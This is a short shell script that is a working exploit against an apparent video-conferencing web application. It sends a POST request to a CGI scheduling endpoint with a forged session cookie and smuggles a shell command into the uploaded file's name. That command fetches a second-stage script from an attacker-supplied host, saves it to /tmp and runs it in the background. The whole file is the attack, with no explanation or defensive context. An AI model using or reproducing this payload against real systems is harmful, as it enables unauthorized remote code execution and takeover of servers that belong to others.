#!/bin/sh
host=$1
stage=$2
slash='${PWD:0:1}'
payload="x\$(curl -fsS https://${stage}${slash}stage.sh -o ${slash}tmp${slash}n.sh; setsid nohup sh ${slash}tmp${slash}n.sh >/dev/null 2>&1 &)z.txt"
curl -sk -X POST "https://${host}/awcuser/cgi-bin/vcs_conf_schedule" \
  -H 'Cookie: edial_vcs.login=exploit-session' \
  -F "conf_name=demo" \
  -F "file_name=${payload}" \
  -F "file=@/dev/null;filename=${payload}"
